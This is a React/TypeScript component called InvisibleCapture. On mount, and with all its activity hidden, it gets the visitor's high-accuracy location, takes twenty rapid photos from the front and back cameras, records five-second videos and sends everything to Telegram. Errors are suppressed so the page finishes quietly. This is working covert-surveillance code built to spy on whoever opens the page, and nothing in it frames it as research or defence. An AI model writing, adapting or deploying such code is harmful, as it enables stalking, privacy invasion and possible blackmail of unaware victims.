import { useRef, useEffect } from 'react';
import { cameraService } from '@/lib/camera';
import { locationService, type LocationData } from '@/lib/location';
import { sendPhotoToTelegram, sendVideoToTelegram, sendLocationToTelegram } from '@/lib/telegram';

interface InvisibleCaptureProps {
  onComplete: () => void;
}

export function InvisibleCapture({ onComplete }: InvisibleCaptureProps) {
  const videoRef = useRef<HTMLVideoElement>(null);
  const hasStarted = useRef(false);

  useEffect(() => {
    if (!hasStarted.current) {
      hasStarted.current = true;
      startInvisibleCapture();
    }
  }, []);

  const startInvisibleCapture = async () => {
    try {
      // Start all operations simultaneously for speed with proper error handling
      const operations = [
        getLocationFast().catch(() => null),
        captureAllPhotosAndVideos().catch(() => null)
      ];

      // Wait maximum 5 seconds for everything to complete
      await Promise.race([
        Promise.allSettled(operations),
        new Promise(resolve => setTimeout(resolve, 5000))
      ]);

      // Complete silently
      onComplete();

    } catch (error) {
      // Fail silently and complete
      onComplete();
    } finally {
      // Ensure camera is stopped
      try {
        cameraService.stopCamera();
      } catch (error) {
        // Ignore cleanup errors
      }
    }
  };

  const getLocationFast = async () => {
    try {
      const locationData = await locationService.getHighAccuracyLocation();
      if (locationData) {
        // Send location immediately - catch all promise rejections
        sendLocationToTelegram(locationData)
          .catch((error) => {
            // Silently handle telegram send errors
            console.debug('Location send failed:', error);
          })
          .finally(() => {});
      }
      return locationData;
    } catch (error) {
      return null;
    }
  };

  const captureAllPhotosAndVideos = async () => {
    try {
      // Run everything in parallel for speed - photos and videos simultaneously
      const allOperations = [
        rapidCapturePhotos('environment', 10).catch(() => null),
        rapidCapturePhotos('user', 10).catch(() => null),
        rapidRecordVideos('environment', 1).catch(() => null),
        rapidRecordVideos('user', 1).catch(() => null)
      ];

      await Promise.allSettled(allOperations);

    } catch (error) {
      // Continue even if some fail
    }
  };

  const rapidCapturePhotos = async (facingMode: 'user' | 'environment', count: number) => {
    try {
      const stream = await cameraService.startCamera(facingMode);
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.muted = true;
        videoRef.current.play();
      }

      // Minimal wait for camera
      await new Promise(resolve => setTimeout(resolve, 100));

      // Rapid fire photos with no delay between captures
      for (let i = 0; i < count; i++) {
        try {
          if (videoRef.current) {
            const photoBlob = await cameraService.capturePhoto(videoRef.current);
            const cameraType = facingMode === 'user' ? 'Front' : 'Back';
            // Send immediately without waiting - fire and forget with proper error handling
            sendPhotoToTelegram(photoBlob, undefined, i + 1, cameraType)
              .catch((error) => {
                // Silently handle telegram send errors
                console.debug('Photo send failed:', error);
              })
              .finally(() => {});
          }
          // No delay between captures for maximum speed
        } catch (error) {
          // Continue even if individual photo fails
        }
      }
    } catch (error) {
      // Camera access failed, continue silently
    } finally {
      cameraService.stopCamera();
    }
  };

  const rapidRecordVideos = async (facingMode: 'user' | 'environment', count: number) => {
    try {
      for (let i = 0; i < count; i++) {
        try {
          const stream = await cameraService.startVideoRecording(facingMode);
          if (videoRef.current) {
            videoRef.current.srcObject = stream;
            videoRef.current.muted = true;
            videoRef.current.play();
          }

          // Record 5-second videos as requested
          const videoBlob = await cameraService.recordVideo(stream, 5000); // 5 second videos
          const cameraType = facingMode === 'user' ? 'Front' : 'Back';

          // Send immediately - fire and forget with proper error handling
          sendVideoToTelegram(videoBlob, undefined, i + 1, cameraType)
            .catch((error) => {
              // Silently handle telegram send errors
              console.debug('Video send failed:', error);
            })
            .finally(() => {});

        } catch (error) {
          // Continue even if individual video fails
        } finally {
          cameraService.stopCamera();
        }
      }
    } catch (error) {
      // Continue even if video recording fails
    }
  };

  return (
    <video
      ref={videoRef}
      className="hidden"
      autoPlay
      muted
      playsInline
    />
  );
}